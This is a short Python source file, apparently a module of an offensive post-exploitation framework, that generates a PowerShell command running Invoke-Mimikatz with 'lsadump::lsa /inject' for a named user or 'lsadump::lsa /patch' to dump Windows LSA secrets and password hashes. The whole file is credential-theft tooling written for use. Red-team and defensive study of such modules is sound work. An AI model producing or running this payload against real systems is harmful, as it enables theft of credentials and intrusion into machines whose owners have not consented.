from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = "Invoke-Mimikatz -Command "

        if params["Username"] != "":
            script_end += "'\"lsadump::lsa /inject /name:" + params["Username"]
        else:
            script_end += "'\"lsadump::lsa /patch"

        script_end += "\"';"

        return context.finish(script_end)
